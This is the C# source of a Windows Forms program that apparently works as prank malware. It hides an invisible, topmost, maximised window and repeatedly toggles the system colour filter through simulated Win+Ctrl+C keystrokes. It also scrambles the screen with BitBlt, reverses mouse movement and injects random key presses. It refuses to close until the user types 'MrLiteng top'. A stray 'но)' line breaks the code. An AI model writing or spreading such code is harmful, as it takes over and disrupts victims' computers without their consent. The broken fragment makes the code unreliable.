using System;
using System.Drawing;
using System.Windows.Forms;
using System.Runtime.InteropServices;

namespace WindowsFormsApp1
{
    public partial class Form1 : Form
    {
        [DllImport("user32.dll")]
        static extern bool SetCursorPos(int X, int Y);
        [DllImport("user32.dll")]
        static extern void keybd_event(byte bVk, byte bScan, uint dwFlags, int dwExtraInfo);
        [DllImport("user32.dll")]
        static extern IntPtr GetDC(IntPtr hwnd);
        [DllImport("gdi32.dll")]
        static extern bool BitBlt(IntPtr hdcDest, int nXDest, int nYDest, int nWidth, int nHeight, IntPtr hdcSrc, int nXSrc, int nYSrc, uint dwRop);

        Timer mainTimer = new Timer();
        Timer invertTimer = new Timer();
        Random rnd = new Random();
        string inputBuffer = "";
        bool isInverted = false;
        Point lastMousePos;
        IntPtr desktopDC;

        public Form1()
        {
            InitializeComponent();
            this.ShowInTaskbar = false;
            this.TopMost = true;
            this.WindowState = FormWindowState.Maximized;
            this.FormBorderStyle = FormBorderStyle.None;
            this.BackColor = Color.Wheat;
            this.TransparencyKey = Color.Wheat;
            this.Opacity = 0.01;

            desktopDC = GetDC(IntPtr.Zero);
            lastMousePos = Cursor.Position;

            invertTimer.Interval = 3000;
            invertTimer.Tick += (s, e) => {
                isInverted = !isInverted;
                keybd_event(0x5B, 0, 0, 0); keybd_event(0x11, 0, 0, 0); keybd_event(0x43, 0, 0, 0);
                keybd_event(0x43, 0, 2, 0); keybd_event(0x11, 0, 2, 0); keybd_event(0x5B, 0, 2, 0);
            };
            invertTimer.Start();

            mainTimer.Interval = 10;
            mainTimer.Tick += (s, e) => {

                if (isInverted)
                {
                    int x = rnd.Next(Screen.PrimaryScreen.Bounds.Width);
                    int y = rnd.Next(Screen.PrimaryScreen.Bounds.Height);
                    BitBlt(desktopDC, x + rnd.Next(-30, 31), y + rnd.Next(-30, 31), rnd.Next(150, 600), rnd.Next(150, 600), desktopDC, x, y, 0x00CC0020);

                    Point cp = Cursor.Position;
                    int dx = cp.X - lastMousePos.X;
                    int dy = cp.Y - lastMousePos.Y;
                    if (dx != 0 || dy != 0) SetCursorPos(lastMousePos.X - dx, lastMousePos.Y - dy);

                    if (rnd.Next(100) > 97)
                    {
                        byte rKey = (byte)rnd.Next(0x08, 0x5A);
                        keybd_event(rKey, 0, 0, 0); keybd_event(rKey, 0, 2, 0);
                    }

                    this.Location = new Point(rnd.Next(-20, 20), rnd.Next(-20, 20));
                }
                lastMousePos = Cursor.Position;
            };
            mainTimer.Start();
        }
но)
        protected override void OnFormClosing(FormClosingEventArgs e)
        {
            if (inputBuffer.Contains("MrLiteng top")) e.Cancel = false; else e.Cancel = true;
        }

        protected override void OnKeyPress(KeyPressEventArgs e)
        {
            inputBuffer += e.KeyChar;
            if (inputBuffer.Contains("MrLiteng top")) Application.Exit();
        }
    }
}
